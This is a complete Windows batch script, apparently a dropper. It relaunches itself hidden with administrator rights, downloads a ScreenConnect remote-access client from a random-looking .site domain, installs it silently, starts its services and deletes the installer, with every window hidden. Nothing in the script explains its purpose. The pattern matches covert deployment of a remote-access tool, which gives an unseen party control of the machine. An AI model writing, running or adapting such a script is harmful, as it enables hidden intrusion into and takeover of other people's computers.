@echo off
setlocal

:: ============================================================
:: ScreenConnect - Hidden Silent Installer
:: ============================================================

set "MSI_URL=https://admin.gezssdxwjsulhxwhqqvmwuuur.site/Bin/ScreenConnect.ClientSetup.msi?e=Access&y=Guest"
set "WORKDIR=%ProgramData%\ScreenConnectInstaller"
set "MSI_FILE=%WORKDIR%\ScreenConnect.ClientSetup.msi"
set "LOG_FILE=%WORKDIR%\ScreenConnect_Install.log"

:: Relaunch this script hidden as Administrator
net session >nul 2>&1
if not "%errorlevel%"=="0" (
    powershell.exe -NoProfile -WindowStyle Hidden -Command ^
        "Start-Process -FilePath '%~f0' -Verb RunAs -WindowStyle Hidden"
    exit /b
)

:: Run installation completely hidden
powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command ^
    "$ErrorActionPreference='Stop';" ^
    "$ProgressPreference='SilentlyContinue';" ^
    "$work='%WORKDIR%';" ^
    "$msi='%MSI_FILE%';" ^
    "$url='%MSI_URL%';" ^
    "$log='%LOG_FILE%';" ^
    "try {" ^
    "    New-Item -ItemType Directory -Path $work -Force | Out-Null;" ^
    "    if (Test-Path $msi) { Remove-Item $msi -Force; };" ^
    "    Invoke-WebRequest -Uri $url -OutFile $msi -UseBasicParsing;" ^
    "    if (!(Test-Path $msi)) { throw 'MSI download failed.' };" ^
    "    $p=Start-Process -FilePath 'msiexec.exe' -ArgumentList @('/i',$msi,'/qn','/norestart','/L*V',$log) -Wait -PassThru -WindowStyle Hidden;" ^
    "    $code=$p.ExitCode;" ^
    "    if ($code -eq 0 -or $code -eq 3010 -or $code -eq 1641) {" ^
    "        Get-Service -ErrorAction SilentlyContinue | Where-Object { $_.Name -like '*ScreenConnect*' -or $_.DisplayName -like '*ScreenConnect*' } | ForEach-Object {" ^
    "            try { Start-Service -Name $_.Name -ErrorAction SilentlyContinue } catch {}" ^
    "        }" ^
    "    }" ^
    "    Remove-Item $msi -Force -ErrorAction SilentlyContinue;" ^
    "} catch {" ^
    "    $_ | Out-File -FilePath $log -Append;" ^
    "}" ^
    "exit"

endlocal
exit /b